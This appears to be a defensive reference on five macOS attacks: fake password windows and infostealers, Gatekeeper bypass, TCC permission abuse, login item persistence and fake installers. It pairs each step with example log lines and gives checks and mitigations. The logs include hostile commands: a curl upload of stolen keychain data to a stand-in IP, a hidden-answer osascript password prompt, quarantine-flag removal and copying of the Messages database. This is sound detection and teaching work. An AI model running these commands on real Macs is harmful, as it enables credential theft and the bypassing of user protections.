# macOS

reviewed: 2026-12-28

## mac-password-stealers
title: Mac password stealers
on: macos
category: credential-and-identity
attack: T1056.002, T1555.001, T1204.004
also: Mac infostealer, macOS infostealer, fake password window, ClickFix on a Mac, osascript, hidden answer, dscl authonly
tools: SHub Stealer, *MacSync, ClickLock, PamStealer, CrashStealer
links: artefact-macos-keychain, artefact-browser-password-databases, artefact-shell-history, attack-launchagent-and-launchdaemon-persistence
source: Microsoft, fake Mac tools and the stealers behind them | https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/
source: Jamf, PamStealer | https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/
source: The Hacker News, ClickLock | https://thehackernews.com/2026/07/new-clicklock-macos-stealer-kills-apps.html
source: Apple, what Terminal does about a paste | https://support.apple.com/guide/security/terminal-and-script-protections-sece3b202c4b/web
source: Apple, the eslogger command | https://keith.github.io/xcode-man-pages/eslogger.1.html
source: Apple, the dscl command | https://keith.github.io/xcode-man-pages/dscl.1.html
source: Elastic, a rule for password windows | https://github.com/elastic/detection-rules/blob/main/rules/macos/credential_access_promt_for_pwd_via_osascript.toml
source: MITRE ATT&CK, GUI Input Capture | https://attack.mitre.org/techniques/T1056/002/
source: MITRE ATT&CK, Malicious Copy and Paste | https://attack.mitre.org/techniques/T1204/004/

Nobody breaks into the Mac. A window appears that looks like one of Apple's, says that something needs the password, and waits for the owner to type it.

That one password opens the keychain, where the Mac keeps the others. Saved logins, browser cookies and crypto wallets then leave together in a zip file.

### Steps
who: bad = Attacker's server | hands out the script | cloud
who: mac = Mac | runs what it is given | laptop
who: you = Mac's owner | wanted a free app | user

bad > you: "Paste this to install it"
A web page offers an app, or asks you to prove that you are human. Either way, it gives you a line to paste into Terminal.
quiet: The Mac makes no record of a paste. The page is in the browser's history, and the line is usually in the shell's.

you > mac: Run the line
It fetches a script and runs it at once. Gatekeeper, which checks apps that you open, never gets to look at it.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/curl
event.exec.args = curl -fsSL https://files.example/install ! Where the script came from. Look for other Macs that asked for the same address.

mac > you: Show a false password window
It can carry Apple's icon and the owner's real name, and it hides what is typed.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/osascript ! The Mac's own tool for running AppleScript.
event.exec.args = osascript -e display dialog "macOS needs your password" with hidden answer ! "hidden answer" turns the typing into dots.

mac > mac: Try the password
The script tests it on the Mac itself. If it is wrong, the window comes straight back.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/dscl
event.exec.args = dscl . -authonly jo ! This tests a password and does nothing else.
then: PamStealer does the test inside its own program, so there is no dscl to find.

mac > bad: Send it all away
The keychain, the browser's passwords and cookies, and any wallets are zipped up and sent.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/curl
event.exec.args = curl -X POST --data-binary @/tmp/sync_4821/out.zip http://203.0.113.52/ ! A zip file from /tmp, sent to a bare number.

### Check
- Look for osascript with "hidden answer", then dscl with "-authonly" soon after. Finding neither does not clear the Mac.
- Ask what was installed that day, and read the shell's history for a line that was pasted.
- Look for new files in ~/Library/LaunchAgents. ClickLock leaves two there, so that it can ask again at the next sign-in.

### Normal
macOS asks for your password just after you install something or change a setting. Company tools such as Jamf and Intune also make windows with osascript, so learn which scripts yours runs.

### Stop
- Never paste a line into Terminal because a web page told you to. Get apps from the App Store, or from the maker's own site.
- Keep macOS up to date. Since version 26.4 it can warn about a paste, and it blocks one that leads to an address known to be bad.
- If the password was typed, sign out of everything from another device, then change every password that was saved. A stolen cookie works without one.

### Find
Programs as they start | sudo eslogger exec | macOS | command | Live only. Terminal needs Full Disk Access first.
The pasted line | ~/.zsh_history | macOS | path | Terminal opens zsh unless you have changed it.
What it was after | ~/Library/Keychains/login.keychain-db | macOS | path | A copy of this file anywhere else is a bad sign.

## gatekeeper-bypass
title: Getting past Gatekeeper
on: macos
category: endpoint-and-persistence
attack: T1553.001
also: Gatekeeper bypass, com.apple.quarantine, quarantine flag, xattr, spctl, Open Anyway, notarization, unsigned Mac app
links: attack-fake-mac-installers, attack-mac-password-stealers, attack-drive-by-download, artefact-code-signing-certificates-and-private-keys
source: Apple, Gatekeeper | https://support.apple.com/guide/security/gatekeeper-and-runtime-protection-sec5599b66df/web
source: Apple, opening an app from an unknown developer | https://support.apple.com/guide/mac-help/mh40616/mac
source: Apple, the change in macOS Sequoia | https://developer.apple.com/news/?id=saqachfa
source: Apple, the override event | https://developer.apple.com/documentation/endpointsecurity/es_event_gatekeeper_user_override_t
source: Microsoft, the Achilles hole and the quarantine mark | https://www.microsoft.com/en-us/security/blog/2022/12/19/gatekeepers-achilles-heel-unearthing-a-macos-vulnerability/
source: Apple, the setting that stops overrides | https://developer.apple.com/documentation/devicemanagement/systempolicymanaged
source: The spctl command | https://keith.github.io/xcode-man-pages/spctl.8.html
source: MITRE ATT&CK, Gatekeeper Bypass | https://attack.mitre.org/techniques/T1553/001/

When you download an app, the browser puts a small mark on it. The first time you open it, a part of macOS called Gatekeeper sees the mark and asks two things: is the maker known, and has Apple checked this? If not, the app will not open.

So attackers work on the person and not on the lock. A web page that says "the warning is normal, do this" is usually enough. Without the mark, the question about an unknown maker may never be asked.

### Steps
who: bad = Attacker's web page | offers the app | cloud
who: mac = Mac | runs Gatekeeper | laptop
who: you = Mac's owner | wants the app | user

bad > mac: Send the app
The browser saves it and adds the mark.
log: mac | The mark on the file | on the Mac
com.apple.quarantine = 0083;6b322858;Safari;5C1E7A40-... ! Flags, the time, the program that fetched it, and a number.
then: It is kept with the file. Read it with "xattr -p com.apple.quarantine" and the file's name.

mac > you: "Not opened"
Gatekeeper finds no known maker, and stops the app.
quiet: This is the protection doing its work. The danger is in what the owner does next.

you > mac: Press "Open Anyway"
The page has a picture that shows where to click: System Settings, then Privacy & Security. Since macOS 15, a Control-click on the app is no longer enough.
log: mac | Endpoint Security, GATEKEEPER_USER_OVERRIDE | on the Mac
file = /Users/jo/Downloads/Meeting Setup.app ! Opened by hand, against the warning.
signing_info = (none) ! Nobody has put their name to it.
then: Every one of these deserves a look. There should be few.

you > mac: Or paste a line that removes the mark
Some pages ask for this instead. Afterwards there is nothing for Gatekeeper to see.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /usr/bin/xattr
event.exec.args = xattr -d com.apple.quarantine /Users/jo/Downloads/Meeting Setup.app ! "-d" is delete.

bad > mac: Or never have the mark at all
A file fetched with curl, or copied from a USB stick, may not get one.
quiet: No mark, so no question and no override record. Look for curl saving a file that is then started.

### Check
- Find where the app came from. The browser's history shows the page, and the mark shows which program fetched it.
- Look at the maker's name with "codesign -dv --verbose=4". An app with no name, or one that does not fit, should go.
- See whether the same app was allowed on other Macs. If several people did it on one day, they were all sent the same page.

### Normal
Developers and people who use Homebrew remove the mark now and then, and small free apps often have no known maker. It should be the same few people. Somebody in accounts who does it for the first time has probably been talked into it.

### Stop
- Set Gatekeeper through device management, so that people cannot loosen it. Then try an unsigned app yourself, to see what they are still offered.
- Tell people that a page which explains how to get past a warning is itself the warning.
- Keep macOS up to date. Holes such as Achilles (CVE-2022-42821) let an app through with no question at all, until they were mended.

### Find
Is it on? | spctl --status | macOS | command | It should say "assessments enabled".
What would Gatekeeper say? | spctl --assess -vv "/Applications/Name.app" | macOS | command | Shows whether it is accepted, and who made it.
Overrides as they happen | sudo eslogger gatekeeper_user_override | macOS | command | Only while it runs. "eslogger --list-events" shows whether your version has it.

## mac-privacy-permission-abuse
title: Mac privacy permission abuse (TCC)
on: macos
category: endpoint-and-persistence
attack: T1548.006
also: TCC bypass, Transparency Consent and Control, TCC.db, Full Disk Access, tccd, tccutil, screen recording permission, accessibility permission
links: attack-mac-password-stealers, attack-fake-mac-installers, artefact-browser-cookies-and-session-stores, artefact-macos-keychain
source: Apple, how access to files is controlled | https://support.apple.com/guide/security/controlling-app-access-to-files-secddd1d86a6/web
source: Apple, the privacy settings | https://support.apple.com/guide/mac-help/change-privacy-security-settings-on-mac-mchl211c911f/mac
source: Objective-See, the new record and what it holds | https://objective-see.org/blog/blog_0x7F.html
source: Microsoft, powerdir | https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/
source: Microsoft, HM Surf | https://www.microsoft.com/en-us/security/blog/2024/10/17/new-macos-vulnerability-hm-surf-could-lead-to-unauthorized-data-access/
source: Microsoft, Sploitlight | https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/
source: Elastic, a rule for changes to the list | https://github.com/elastic/detection-rules/blob/main/rules/macos/defense_evasion_privacy_controls_tcc_database_modification.toml
source: The tccutil command | https://keith.github.io/xcode-man-pages/tccutil.1.html
source: MITRE ATT&CK, TCC Manipulation | https://attack.mitre.org/techniques/T1548/006/

A Mac asks before an app may use the camera, the microphone or your documents. Your answers are kept in a list, and an app that you said yes to is not asked about again. Apple's name for this is TCC.

An attacker wants to be on that list, or to borrow the place of an app that already is. The strongest entry is Full Disk Access. It opens mail, messages, browser data and backups, all with one switch.

### Steps
who: bad = Attacker's app | looks like a useful tool | app
who: mac = Mac | keeps the list | laptop
who: you = Mac's owner | says yes or no | user

bad > you: "Turn this on to continue"
The app shows a friendly picture of the settings page, with an arrow to the switch.
quiet: A picture inside an app is not recorded. macOS never turns Full Disk Access on by itself, so the owner has to be persuaded.

you > mac: Turn on Full Disk Access
The owner flips the switch and types their password. The list has a new name on it.
log: mac | Endpoint Security, TCC_MODIFY | on the Mac
service = SystemPolicyAllFiles ! Apple's name for Full Disk Access.
identity = com.fastclean.helper ! Who got it. Look up the maker.
right = Allowed
reason = User Set (via Preferences) ! A person did this, by hand, in System Settings.
then: This record is new in macOS 15.4. Older Macs keep the answer and make no event.

bad > mac: Read whatever it likes
Mail, messages and the browser's files are open to it now.
quiet: Reading a file is not written down. A security product that watches files may see it.

bad > mac: Or borrow somebody else's yes
A script that runs in Terminal gets what Terminal was given. If Terminal has Full Disk Access, so does everything typed or pasted there.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/zsh
event.exec.target.executable.path = /bin/cp
event.exec.args = cp /Users/jo/Library/Messages/chat.db /tmp/.m ! The message history, copied to a hidden file. Nobody was asked.

bad > mac: Or edit the list
A program with Full Disk Access can change one person's list. The list for the whole Mac is safe while a protection called SIP is on, unless there is a hole.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/bash
event.exec.target.executable.path = /usr/bin/sqlite3
event.exec.args = sqlite3 /Users/jo/Library/Application Support/com.apple.TCC/TCC.db ... ! No ordinary program opens this file with a database tool.

### Check
- Read three lists in System Settings, under Privacy & Security: Full Disk Access, Accessibility, and screen recording. Ask about each name.
- See whether Terminal, or another program that runs scripts, has Full Disk Access.
- Run "csrutil status". If System Integrity Protection is off, the list cannot be trusted.

### Normal
Backup and security products need Full Disk Access. Video calls need the camera, the microphone and the screen, and remote support needs Accessibility. Each is asked for soon after the program is installed, and seldom again.

### Stop
- Take Full Disk Access away from Terminal when a job is done.
- Give work apps their permissions through device management, and tell people that they will never be asked to flip these switches.
- Install updates soon. Microsoft keeps finding ways round this, and Apple mends them: powerdir in 2021, HM Surf in 2024 and Sploitlight in 2025.

### Find
One person's list | ~/Library/Application Support/com.apple.TCC/TCC.db | macOS | path | Work on a copy. Reading it needs Full Disk Access.
The list for the whole Mac | /Library/Application Support/com.apple.TCC/TCC.db | macOS | path | Who has Full Disk Access is written here.
Take an app off every list | tccutil reset All com.fastclean.helper | macOS | command | It then has to ask again.

## mac-login-item-persistence
title: Mac login item persistence
on: macos
category: endpoint-and-persistence
attack: T1547.015
also: Open at Login, SMAppService, SMLoginItemSetEnabled, System Events login item, BackgroundItems, sfltool, background task management
links: attack-launchagent-and-launchdaemon-persistence, attack-shell-startup-file-persistence, attack-mac-password-stealers, attack-startup-folder-persistence
source: Apple, managing login items | https://support.apple.com/guide/deployment/manage-login-items-background-tasks-mac-depdca572563/web
source: Apple, the settings page | https://support.apple.com/guide/mac-help/change-login-items-extensions-settings-mtusr003/mac
source: Apple, the background item event | https://developer.apple.com/documentation/endpointsecurity/es_event_btm_launch_item_add_t
source: Apple, what one item holds | https://developer.apple.com/documentation/endpointsecurity/es_btm_launch_item_t
source: Elastic, a rule for hidden login items | https://github.com/elastic/detection-rules/blob/main/rules/macos/persistence_creation_hidden_login_item_osascript.toml
source: MITRE ATT&CK, Login Items | https://attack.mitre.org/techniques/T1547/015/

Every Mac has a list of apps that open when you sign in. You can add one yourself, and an app can add itself. Malware that has been opened once does the second.

It needs no administrator and no odd file in a system folder. The item is in plain sight, under a name such as "Updater", and most people never look at the page.

### Steps
who: bad = Attacker's app | was opened once | app
who: mac = Mac | keeps the list of items | laptop
who: you = Mac's owner | signs in each morning | user

bad > mac: Ask to be on the list
A script tells the Mac to open this app at every sign-in, and to hide its window.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /Users/jo/Applications/Updater.app/Contents/MacOS/Updater
event.exec.target.executable.path = /usr/bin/osascript
event.exec.args = osascript -e tell application "System Events" to make login item ... hidden:true ! "hidden" keeps the window out of sight. Honest apps rarely ask for that.
then: A newer app asks macOS itself and starts no script. The next record is then the first one you get.

mac > mac: Write it down
The Mac adds the item to its own list.
log: mac | Endpoint Security, BTM_LAUNCH_ITEM_ADD | on the Mac
item_url = file:///Users/jo/Applications/Updater.app ! Most apps are in /Applications. This one is in a person's own folder.
app_url = file:///Users/jo/Applications/Updater.app
managed = false ! Your device management did not put it there.
instigator = /System/Library/CoreServices/System Events.app ! The program that did the adding, on behalf of the script.

mac > you: Open it, day after day
At each sign-in the app opens again. There is no window, and no icon to notice.
log: mac | Endpoint Security, EXEC | on the Mac
event.exec.target.executable.path = /Users/jo/Applications/Updater.app/Contents/MacOS/Updater ! The same path, a few seconds after every sign-in.

you > mac: Throw the app away
The owner drags it to the bin. The entry in the list stays, and points to nothing.
quiet: Nothing is recorded, but this helps you. A dead entry shows where the app used to be.

### Check
- Open System Settings, then General, then Login Items & Extensions. Ask the owner about each line under "Open at Login".
- For a name you do not know, find the app and see who signed it.
- See when the app's file was made, and what was downloaded that day.

### Normal
Password managers, chat, cloud storage and window tools put themselves here, and usually have a switch for it in their own settings. They are in /Applications, and have a known maker.

### Stop
- With device management, choose which items are allowed for work, and tell people about the rest.
- To remove one, take it off the list, quit the app, and then delete it. If it comes back, look for a launch agent that puts it there.

### Find
The whole list | sudo sfltool dumpbtm > items.txt | macOS | command | Login items, agents and daemons together. Read the name and the path of each.
Only what opens at sign-in | osascript -e 'tell application "System Events" to get the name of every login item' | macOS | command | Asks for permission the first time.

## fake-mac-installers
title: Fake Mac installers
on: macos
category: endpoint-and-persistence
attack: T1204.002, T1546.016
also: malicious dmg, malicious pkg, trojanized Mac app, postinstall script, fake Mac app, malvertising, notarized malware
tools: MacSync, Odyssey, AppleJeus
links: attack-gatekeeper-bypass, attack-mac-password-stealers, attack-mac-login-item-persistence, attack-supply-chain-compromise, attack-drive-by-download
source: Apple, the three layers against malware | https://support.apple.com/guide/security/protecting-against-malware-sec469d47bd8/web
source: Apple, opening apps safely | https://support.apple.com/en-us/102445
source: Jamf, a stealer that Apple had checked | https://www.jamf.com/blog/macsync-stealer-evolution-code-signed-swift-malware-analysis/
source: Apple, the event for a mounted disk | https://developer.apple.com/documentation/endpointsecurity/es_event_mount_t
source: Elastic, a rule for installers that call out | https://github.com/elastic/detection-rules/blob/main/rules/macos/execution_installer_package_spawned_network_event.toml
source: The installer command, and where it logs | https://keith.github.io/xcode-man-pages/installer.8.html
source: The pkgutil command | https://keith.github.io/xcode-man-pages/pkgutil.1.html
source: MITRE ATT&CK, Installer Packages | https://attack.mitre.org/techniques/T1546/016/
source: MITRE ATT&CK, Malicious File | https://attack.mitre.org/techniques/T1204/002/

Somebody searches for a meeting app and clicks the first result, which is an advert. The page looks right and the download looks right. The app inside is the attacker's, or a real one with something added.

An installer package may carry a script, and with the owner's password that script runs as root. It is the shortest way there is from a web page to full control of a Mac.

### Steps
who: bad = Attacker's web page | copies a real one | cloud
who: mac = Mac | installs what it is given | laptop
who: you = Mac's owner | wants a meeting app | user

bad > mac: Hand over a disk image
The owner downloads a .dmg file and opens it. It appears on the desktop as if it were a disk.
log: mac | Endpoint Security, MOUNT | on the Mac
f_mntonname = /Volumes/Meeting Setup ! The name of the disk. Search the other Macs for it.
f_fstypename = apfs
then: The page it came from is in the browser's history.

you > mac: Type the password
The package asks for an administrator, as many good ones do.
quiet: This window is Apple's own, and the question is real. What the password is used for is the trouble.

mac > mac: Run the script inside
Before or after the files are copied, the installer runs a script from the package, as root.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /System/Library/PrivateFrameworks/PackageKit.framework/Versions/A/XPCServices/package_script_service.xpc/Contents/MacOS/package_script_service ! The part of the installer that runs scripts.
event.exec.target.executable.path = /bin/bash
event.exec.args = /bin/bash /tmp/PKInstallSandbox.k1Xq9a/Scripts/com.meeting.setup.pV3s/postinstall ... ! Runs once everything else is in place.

mac > bad: Fetch the rest
The package holds almost nothing bad. The script brings in the real program, so a scan of the download finds little.
log: mac | Endpoint Security, EXEC | on the Mac
process.executable.path = /bin/bash
event.exec.target.executable.path = /usr/bin/curl ! An installer should already have what it needs.
event.exec.args = curl -fsSL https://cdn.example/u -o /Library/Application Support/.upd

### Check
- Ask where the file came from, and compare that address with the maker's real one, letter by letter.
- Read the package's signature with pkgutil. The name should be the maker's, and not a person that nobody has heard of.
- Look at what was added to LaunchDaemons, LaunchAgents and the login items in the ten minutes after.

### Normal
Office, printer drivers and VPN programs come as packages, ask for the password and run scripts too. Theirs are signed by the company whose name is on the box, and the same package is on many of your Macs.

### Stop
- Offer the apps that people need in one place, such as the App Store or your company's own portal. Then nobody has to search for them.
- Do not take Apple's check as proof. In 2025, Jamf found a stealer that was signed and had been through it. Apple cancelled the certificate later.
- If one was installed, treat the Mac as lost. Take it off the network, change passwords from another device, and set it up again.

### Find
What the installer did | /var/log/install.log | macOS | path | Each package with its time.
Packages that were installed | pkgutil --pkgs | macOS | command | Add --pkg-info and a name to see when.
Who signed it | pkgutil --check-signature Meeting.pkg | macOS | command | Works on the file, before you open it.
